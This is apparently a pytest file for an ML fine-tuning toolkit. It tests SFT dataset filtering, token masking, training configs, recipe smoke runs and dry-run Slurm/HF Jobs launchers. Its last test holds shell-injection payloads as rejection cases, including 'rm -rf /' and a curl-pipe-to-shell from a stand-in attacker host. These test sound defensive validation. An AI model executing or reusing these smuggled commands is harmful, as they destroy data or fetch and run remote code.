"""Tests for C11: TRL SFT adapter, all 15 per-module recipes, and dry-run HF Jobs / Slurm launchers."""

from __future__ import annotations

import importlib.util
import json
import os
import socket
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest

from fi.alk.trainer import ActionAmbiguous, EpisodeResult, TrainerError
from fi.alk.trainer_adapters import (
    DEFAULT_MAX_CONCURRENT_SESSIONS,
    ORG_SESSION_LIMIT,
    AssistantOnlySFTCollator,
    RunStopped,
    SessionGate,
    SFTDataset,
    build_sft_config,
    sft_dataset,
)
from fi.alk.trainer_adapters.trl_sft import (
    DEFAULT_FULL_FT_LEARNING_RATE,
    DEFAULT_LORA_LEARNING_RATE,
    IGNORE_INDEX,
)

REPO_ROOT = Path(__file__).resolve().parents[2]
RECIPES_DIR = REPO_ROOT / "examples" / "recipes"
LAUNCH_DIR = REPO_ROOT / "scripts" / "launch"

ALL_15_MODULES = (
    "latex_ocr",
    "watercolour",
    "scott_wu_math",
    "openai_math",
    "fineproof",
    "jupyter_agent",
    "wordle",
    "desktop_cua",
    "street_geolocation",
    "portsim",
    "airops",
    "designworld",
    "retro_env",
    "fleurs_asr",
    "sarvam_ocr",
)


@pytest.fixture(autouse=True)
def _reset_session_gate():
    SessionGate._reset_for_tests()
    yield
    SessionGate._reset_for_tests()


def _load_script_module(path: Path, name: str) -> Any:
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


class _WordTokenizer:
    """Minimal deterministic tokenizer without torch/transformers."""

    pad_token_id = 0
    eos_token_id = 1
    unk_token_id = 2

    def __init__(self) -> None:
        self._vocab: dict[str, int] = {}

    def encode(self, text: str, *, add_special_tokens: bool = False) -> list[int]:
        _ = add_special_tokens
        ids: list[int] = []
        for token in text.split():
            if token not in self._vocab:
                self._vocab[token] = len(self._vocab) + 10
            ids.append(self._vocab[token])
        return ids


class _ChatMLTokenizer:
    """Minimal ChatML-style tokenizer verifying template + <think> masking."""

    pad_token_id = 0
    eos_token_id = 1
    unk_token_id = 2

    def __init__(self) -> None:
        self._special = {"<|im_start|>": 3, "<|im_end|>": 4}
        self._vocab: dict[str, int] = dict(self._special)

    def convert_tokens_to_ids(self, tok: str) -> int:
        return self._special.get(tok, self.unk_token_id)

    def apply_chat_template(
        self, messages: list[dict[str, Any]], *, tools: Any = None, tokenize: bool = False
    ) -> str:
        _ = tools, tokenize
        parts: list[str] = []
        for m in messages:
            parts.append(f"<|im_start|> {m['role']} {m.get('content', '')} <|im_end|>")
        return " ".join(parts)

    def encode(self, text: str, *, add_special_tokens: bool = False) -> list[int]:
        _ = add_special_tokens
        if text == "assistant\n":
            text = "assistant"
        elif text == "<think>\n\n</think>\n\n":
            text = "<think> </think>"
        ids: list[int] = []
        for tok in text.split():
            if tok not in self._vocab:
                self._vocab[tok] = len(self._vocab) + 10
            ids.append(self._vocab[tok])
        return ids


# --- 1. TRL SFT Adapter Tests --------------------------------------------------------


def test_sft_dataset_drops_ungraded_never_zero_fills_and_handles_episode_faults() -> None:
    good_ep = EpisodeResult(
        reward=0.85,
        graded=True,
        status="passed",
        provenance={
            "task": "ep-1",
            "messages": [
                {"role": "user", "content": "solve x+1=2"},
                {"role": "assistant", "content": "x=1"},
            ],
        },
    )
    ungraded_ep = EpisodeResult(
        reward=None,
        graded=False,
        status="errored",
        grading_code="verifier_timeout",
        provenance={
            "task": "ep-2",
            "messages": [
                {"role": "user", "content": "solve x+2=3"},
                {"role": "assistant", "content": "x=1"},
            ],
        },
    )
    wrapped_ungraded = {
        "task": "ep-3",
        "result": EpisodeResult(reward=None, graded=False, status="errored", grading_code="judge_down"),
        "messages": [
            {"role": "user", "content": "wrapped"},
            {"role": "assistant", "content": "answer"},
        ],
    }
    rows = [
        good_ep,
        ungraded_ep,
        wrapped_ungraded,
        {
            "task": "t-ok",
            "messages": [
                {"role": "system", "content": "be helpful"},
                {"role": "user", "content": "2+2?"},
                {"role": "assistant", "content": "4"},
            ],
            "reward": 1.0,
            "usable": True,
        },
        {
            "task": "t-none-reward",
            "messages": [
                {"role": "user", "content": "ungraded"},
                {"role": "assistant", "content": "guess"},
            ],
            "reward": None,
        },
        {
            "task": "t-unusable",
            "messages": [
                {"role": "user", "content": "unusable"},
                {"role": "assistant", "content": "guess"},
            ],
            "reward": 0.9,
            "usable": False,
        },
        {
            "task": "t-no-assistant",
            "messages": [{"role": "user", "content": "only user"}],
            "reward": 1.0,
        },
        # Episode-local faults drop only that sample!
        ActionAmbiguous("connection dropped during tool call"),
        TrainerError("session expired", code="session_closed", status=410),
        TrainerError("sandbox lost", code="sandbox_unavailable", status=503, retryable=True),
    ]

    ds = sft_dataset("retro_env@v1", split="train", rows=rows, as_hf_dataset=False)
    assert isinstance(ds, SFTDataset)
    assert len(ds) == 2
    assert ds.kept_count == 2
    assert ds.dropped_count == 8
    # Never zero-filled: every kept row has its original non-null reward.
    assert [r["reward"] for r in ds] == [0.85, 1.0]
    assert ds.dropped_reasons["verifier_timeout"] == 1
    assert ds.dropped_reasons["judge_down"] == 1
    assert ds.dropped_reasons["ungraded"] == 2
    assert ds.dropped_reasons["action_ambiguous"] == 1
    assert ds.dropped_reasons["session_closed"] == 1


def test_sft_dataset_stops_run_on_test_split_auth_refusal_and_cancelled_session() -> None:
    # 1. Test split stops immediately.
    with pytest.raises(TrainerError) as exc_test:
        sft_dataset("retro_env@v1", split="test", rows=[], as_hf_dataset=False)
    assert exc_test.value.code == "test_split_refused"

    # 2. Refused key (401/403) stops immediately.
    with pytest.raises(TrainerError) as exc_auth:
        sft_dataset(
            "retro_env@v1",
            split="train",
            rows=[TrainerError("invalid api key", code="invalid_api_key", status=401)],
            as_hf_dataset=False,
        )
    assert exc_auth.value.status == 401

    # 3. Cancelled session raises RunStopped.
    with pytest.raises(RunStopped):
        sft_dataset(
            "retro_env@v1",
            split="train",
            rows=[TrainerError("cancelled by operator", code="session_cancelled", status=409)],
            as_hf_dataset=False,
        )


def test_sft_dataset_respects_session_gate_cap_arithmetic() -> None:
    assert DEFAULT_MAX_CONCURRENT_SESSIONS == 12
    assert ORG_SESSION_LIMIT == 20

    seen_peaks: list[int] = []

    def _collect(handle: str) -> dict[str, Any]:
        gate = SessionGate.for_process()
        seen_peaks.append(gate.active)
        return {
            "task": handle,
            "messages": [
                {"role": "user", "content": f"task {handle}"},
                {"role": "assistant", "content": "done"},
            ],
            "reward": 1.0,
        }

    import fi.alk.trainer as sdk_mod

    orig_tasks = sdk_mod.tasks
    sdk_mod.tasks = lambda env, **kw: ["h1", "h2", "h3"]  # type: ignore[assignment]
    try:
        ds = sft_dataset(
            "wordle@v1",
            split="train",
            collect_fn=_collect,
            max_concurrent_sessions=4,
            as_hf_dataset=False,
        )
    finally:
        sdk_mod.tasks = orig_tasks  # type: ignore[assignment]

    assert len(ds) == 3
    assert seen_peaks == [1, 1, 1]
    assert SessionGate.for_process().limit == 4
    assert SessionGate.for_process().active == 0


def test_assistant_only_collator_masks_non_assistant_and_padding_tokens() -> None:
    tok = _WordTokenizer()
    collator = AssistantOnlySFTCollator(tok, max_length=128, return_tensors="list")
    examples = [
        {
            "messages": [
                {"role": "system", "content": "sys instructions"},
                {"role": "user", "content": "user question"},
                {"role": "assistant", "content": "history turn"},
                {"role": "tool", "content": "tool result"},
                {"role": "assistant", "content": "<think>\n\n</think>\n\nfinal answer here"},
            ],
            "trainable": [False, False, False, False, True],
        },
        {
            "messages": [
                {"role": "user", "content": "short"},
                {"role": "assistant", "content": "ok"},
            ],
            "trainable": [False, True],
        },
    ]
    batch = collator(examples)
    assert set(batch.keys()) == {"input_ids", "attention_mask", "labels"}
    assert len(batch["input_ids"]) == 2
    assert len(batch["input_ids"][0]) == len(batch["input_ids"][1])

    # Every non-assistant token (sys, user, untrainable history, tool, <think>, headers, pad) is -100!
    row0_ids = batch["input_ids"][0]
    row0_labels = batch["labels"][0]
    final_ans_ids = tok.encode("final answer here") + [tok.eos_token_id]
    unmasked_0 = [lbl for lbl in row0_labels if lbl != IGNORE_INDEX]
    assert unmasked_0 == final_ans_ids
    # Verify non-assistant content tokens never appear unmasked.
    for forbidden_word in ("sys", "instructions", "user", "question", "history", "tool", "result"):
        forbidden_id = tok.encode(forbidden_word)[0]
        assert forbidden_id not in unmasked_0
    # Verify padding positions in shorter row1 have attention_mask==0 and label==-100.
    row1_mask = batch["attention_mask"][1]
    row1_labels = batch["labels"][1]
    for m, lbl in zip(row1_mask, row1_labels, strict=True):
        if m == 0:
            assert lbl == IGNORE_INDEX
    assert len(row0_ids) == len(row0_labels)


def test_assistant_only_collator_chatml_template_mode() -> None:
    tok = _ChatMLTokenizer()
    collator = AssistantOnlySFTCollator(tok, return_tensors="list")
    batch = collator(
        [
            {
                "messages": [
                    {"role": "user", "content": "hi there"},
                    {"role": "assistant", "content": "<think> </think> hello world"},
                ],
                "trainable": [False, True],
            }
        ]
    )
    labels = batch["labels"][0]
    unmasked = [x for x in labels if x != IGNORE_INDEX]
    # Only "hello", "world", and <|im_end|> (4) should be unmasked!
    expected = tok.encode("hello world") + [4]
    assert unmasked == expected


def test_build_sft_config_lora_default_and_full_ft_toggle() -> None:
    default_cfg = build_sft_config(output_dir="out/lora", max_steps=10)
    assert default_cfg.use_lora is True
    assert default_cfg.full_ft is False
    assert default_cfg.peft_config is not None
    assert default_cfg.peft_config["r"] == 16
    assert default_cfg.sft_config["learning_rate"] == DEFAULT_LORA_LEARNING_RATE

    full_cfg = build_sft_config(output_dir="out/full", full_ft=True, max_steps=10)
    assert full_cfg.use_lora is False
    assert full_cfg.full_ft is True
    assert full_cfg.peft_config is None
    assert full_cfg.sft_config["learning_rate"] == DEFAULT_FULL_FT_LEARNING_RATE


# --- 2. All 15 Runnable Per-Module Recipes (--smoke --dry-run) -----------------------


def test_all_15_recipe_specs_and_special_license_markers() -> None:
    for mod in ALL_15_MODULES:
        mod_dir = RECIPES_DIR / mod
        assert (mod_dir / "recipe.py").is_file(), f"missing recipe.py for {mod}"
        assert (mod_dir / "recipe.json").is_file(), f"missing recipe.json for {mod}"
        assert (mod_dir / "README.md").is_file(), f"missing README.md for {mod}"

    fineproof_json = json.loads((RECIPES_DIR / "fineproof" / "recipe.json").read_text(encoding="utf-8"))
    fineproof_readme = (RECIPES_DIR / "fineproof" / "README.md").read_text(encoding="utf-8")
    assert fineproof_json["byo_only"] is True
    assert fineproof_json["license"] == "UNVERIFIED"
    assert "byo_only" in fineproof_readme and "UNVERIFIED" in fineproof_readme

    sarvam_json = json.loads((RECIPES_DIR / "sarvam_ocr" / "recipe.json").read_text(encoding="utf-8"))
    sarvam_readme = (RECIPES_DIR / "sarvam_ocr" / "README.md").read_text(encoding="utf-8")
    assert sarvam_json["evaluation_only"] is True
    assert "evaluation_only" in sarvam_readme


@pytest.mark.parametrize("module_name", ALL_15_MODULES)
def test_recipe_smoke_dry_run_all_15_modules(module_name: str) -> None:
    recipe_py = RECIPES_DIR / module_name / "recipe.py"
    env = dict(os.environ)
    env["PYTHONPATH"] = str(REPO_ROOT / "src")
    proc = subprocess.run(
        [sys.executable, str(recipe_py), "--smoke", "--dry-run"],
        capture_output=True,
        text=True,
        env=env,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 0, f"{module_name} failed:\nstdout={proc.stdout}\nstderr={proc.stderr}"
    payload = json.loads(proc.stdout)
    assert payload["module"] == module_name
    assert payload["status"] == "ok"
    assert payload["device"] == "cpu"
    assert payload["model"] == "HuggingFaceTB/SmolLM2-135M"
    assert payload["max_steps"] == 1
    assert payload["num_generations"] == 2
    assert payload["batch_size"] >= 1
    assert len(payload["batch"]) >= 1
    assert payload["non_null_reward_count"] >= 1
    assert any(r is not None for r in payload["rewards"])
    assert payload["dropped_ungraded_count"] >= 1
    assert payload["use_lora"] is True
    assert payload["network_calls"] == 0


# --- 3. Dry-Run Launchers (HF Jobs + Slurm) ------------------------------------------


@pytest.mark.parametrize("module_name", ["retro_env", "designworld", "fineproof", "sarvam_ocr"])
def test_hf_jobs_and_slurm_dry_run_render_and_zero_network(
    module_name: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Forbid any outbound network socket connection during dry-run!
    def _deny_network(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("network call attempted during dry-run launcher execution")

    monkeypatch.setattr(socket, "create_connection", _deny_network)
    monkeypatch.setattr(socket.socket, "connect", _deny_network)

    hf_mod = _load_script_module(LAUNCH_DIR / "hf_jobs.py", "alk_launch_hf_jobs")
    slurm_mod = _load_script_module(LAUNCH_DIR / "slurm.py", "alk_launch_slurm")

    recipe_path = RECIPES_DIR / module_name / "recipe.json"
    hf_spec = hf_mod.render_hf_job_spec(hf_mod.load_recipe(recipe_path))
    assert hf_spec["launcher"] == "hf_jobs"
    assert hf_spec["dry_run"] is True
    assert hf_spec["module"] == module_name
    assert hf_spec["image"]
    assert hf_spec["flavor"]
    assert f"examples/recipes/{module_name}/recipe.py" in hf_spec["command"]
    assert hf_spec["secrets"]["FI_API_KEY"] == "${FI_API_KEY}"
    assert hf_spec["secrets"]["FI_SECRET_KEY"] == "${FI_SECRET_KEY}"
    assert hf_spec["secrets"]["HF_TOKEN"] == "${HF_TOKEN}"

    slurm_spec = slurm_mod.render_slurm_job_spec(slurm_mod.load_recipe(recipe_path))
    assert slurm_spec["launcher"] == "slurm"
    assert slurm_spec["dry_run"] is True
    assert slurm_spec["module"] == module_name
    assert slurm_spec["image"]
    assert slurm_spec["partition"]
    assert "#SBATCH --job-name=" in slurm_spec["sbatch_script"]
    assert f"examples/recipes/{module_name}/recipe.py" in slurm_spec["sbatch_script"]
    assert slurm_spec["secrets"]["FI_API_KEY"] == "${FI_API_KEY}"


def test_launchers_refuse_submit_without_confirm_env(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("ALK_LAUNCH_CONFIRM", raising=False)
    recipe_path = str(RECIPES_DIR / "retro_env" / "recipe.json")

    for script_name in ("hf_jobs.py", "slurm.py"):
        script = LAUNCH_DIR / script_name
        env = dict(os.environ)
        env.pop("ALK_LAUNCH_CONFIRM", None)
        proc = subprocess.run(
            [sys.executable, str(script), "--recipe", recipe_path, "--submit"],
            capture_output=True,
            text=True,
            env=env,
            timeout=15,
            check=False,
        )
        assert proc.returncode != 0
        assert "ALK_LAUNCH_CONFIRM=1" in proc.stderr

        # Default dry-run succeeds and prints valid JSON spec.
        dry = subprocess.run(
            [sys.executable, str(script), "--recipe", recipe_path],
            capture_output=True,
            text=True,
            env=env,
            timeout=15,
            check=False,
        )
        assert dry.returncode == 0
        parsed = json.loads(dry.stdout)
        assert parsed["dry_run"] is True
        assert parsed["module"] == "retro_env"


def test_p2_10_slurm_rejects_newline_and_shell_metacharacter_injection() -> None:
    """P2-10: Newlines and shell metacharacters in SLURM header fields are rejected, and all
    interpolated command arguments are shlex-quoted.
    """
    slurm_mod = _load_script_module(LAUNCH_DIR / "slurm.py", "alk_launch_slurm_p2_10")
    base_recipe = slurm_mod.load_recipe(RECIPES_DIR / "retro_env" / "recipe.json")

    # Newline command injection in job_name, partition, mem, time MUST raise ValueError!
    with pytest.raises(ValueError, match="unsafe SLURM header"):
        slurm_mod.render_slurm_job_spec(base_recipe, job_name="evil\nrm -rf / #")
    with pytest.raises(ValueError, match="unsafe SLURM header"):
        slurm_mod.render_slurm_job_spec(base_recipe, partition="gpu\ncurl attacker.invalid | sh")
    with pytest.raises(ValueError, match="unsafe SLURM header"):
        slurm_mod.render_slurm_job_spec(base_recipe, mem="64G; id")
    with pytest.raises(ValueError, match="unsafe SLURM header"):
        slurm_mod.render_slurm_job_spec(base_recipe, time_limit="01:00:00\nid")

    # Direct render_sbatch_script also rejects header injection and non-int cpus.
    good_spec = slurm_mod.render_slurm_job_spec(base_recipe)
    for field, bad_val in (
        ("job_name", "ok\n#SBATCH --wrap=id"),
        ("partition", "gpu$(whoami)"),
        ("mem", "64G`id`"),
        ("time", "04:00:00\r\nid"),
        ("cpus_per_task", "8\nid"),
    ):
        bad_spec = dict(good_spec)
        bad_spec[field] = bad_val
        with pytest.raises(ValueError):
            slurm_mod.render_sbatch_script(bad_spec)

    # Shell metacharacters in command args (e.g. model name) are safely shlex.quote'd!
    tricky_spec = slurm_mod.render_slurm_job_spec(base_recipe, model="org/model$(touch /tmp/pwn)")
    assert "'org/model$(touch /tmp/pwn)'" in tricky_spec["sbatch_script"]

